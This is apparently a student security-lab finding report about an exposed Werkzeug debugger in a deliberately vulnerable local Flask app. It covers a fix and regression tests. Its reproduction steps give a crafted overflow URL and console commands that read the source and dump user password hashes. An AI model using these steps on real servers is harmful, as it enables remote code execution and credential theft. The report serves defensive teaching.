# SCORING-06: Werkzeug Interactive Debugger Exposed — Remote Code Execution (RCE)

## Overview
The Flask application is started with `app.run(debug=True)`. This enables the
Werkzeug interactive debugger, which is served to the browser whenever an
unhandled exception occurs. The debugger exposes a fully interactive Python
REPL, granting **arbitrary code execution on the server** to any unauthenticated
or authenticated attacker.

| Field | Value |
|---|---|
| **Finding ID** | SCORING-06 |
| **Route** | Any endpoint that raises an exception (e.g. `/api/challenge/<huge_int>`) |
| **Function** | `app.run(...)` at the bottom of `app.py` |
| **Primary CWE** | CWE-215 — Insertion of Sensitive Information Into Debugging Code |
| **Secondary CWE** | CWE-489 — Active Debug Code |
| **Tertiary CWE** | CWE-749 — Exposed Dangerous Method or Function |
| **STRIDE** | Tampering → Remote Code Execution |
| **Severity** | 🔴 Critical |
| **Area** | Scoring Area |
| **Precondition** | None — a single crafted URL triggers the debugger |

## Prerequisites
- Flask app running locally on `http://127.0.0.1:5000`
- A modern browser (Chrome / Edge / Firefox)
- No authentication required to trigger the debugger

## Steps to Reproduce

### 1. Start the vulnerable application
```powershell
cd "C:\Users\omarf\OneDrive - Alexandria University\Desktop\CyberRange_Vulnerable_Starter_Project\CyberRange_Vulnerable_Starter_Project"
python app.py


2. Trigger an unhandled exception with a crafted URL
Open the browser and visit a challenge ID that overflows SQLite's INTEGER:
http://127.0.0.1:5000/api/challenge/990000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000......
Result: the page returns an OverflowError traceback plus a live Python console ([console ready] >>>).
3. Read the full application source code
open(r'C:\Users\omarf\OneDrive - Alexandria University\Desktop\CyberRange_Vulnerable_Starter_Project\CyberRange_Vulnerable_Starter_Project\app.py', encoding='utf-8').read()[:500]
Result: the entire app.py source is returned, revealing all routes, SQL queries, schema, and demo credentials logic


5. Dump the database — steal users, hashes and flags
import sqlite3
conn = sqlite3.connect(r'C:\Users\omarf\OneDrive - Alexandria University\Desktop\CyberRange_Vulnerable_Starter_Project\CyberRange_Vulnerable_Starter_Project\instance\cyberrange.sqlite')
conn.execute('SELECT username,password_hash,role FROM users').fetchall()
Result:
      [('admin','scrypt:32768:8:1$...','admin'),
        ('maya','scrypt:32768:8:1$...','player'),
      ('omar','scrypt:32768:8:1$...','player'),
     ('sara','scrypt:32768:8:1$...','author')]

     Fix
Disable debug mode at the bottom of app.py:

# Before (vulnerable)
app.run(host="127.0.0.1", port=5000, debug=True)

# After (fixed) — safe for both dev and prod
app.run(host="127.0.0.1", port=5000,
        debug=os.environ.get("FLASK_DEBUG") == "1")

        Regression Test
See tests/test_scoring_06_debugger_exposed.py:
test_app_run_not_debug_true — asserts debug=True is gone from app.py
test_no_debugger_on_exception — asserts no traceback/console on bad input
test_normal_api_still_works — ensures valid API responses are unaffected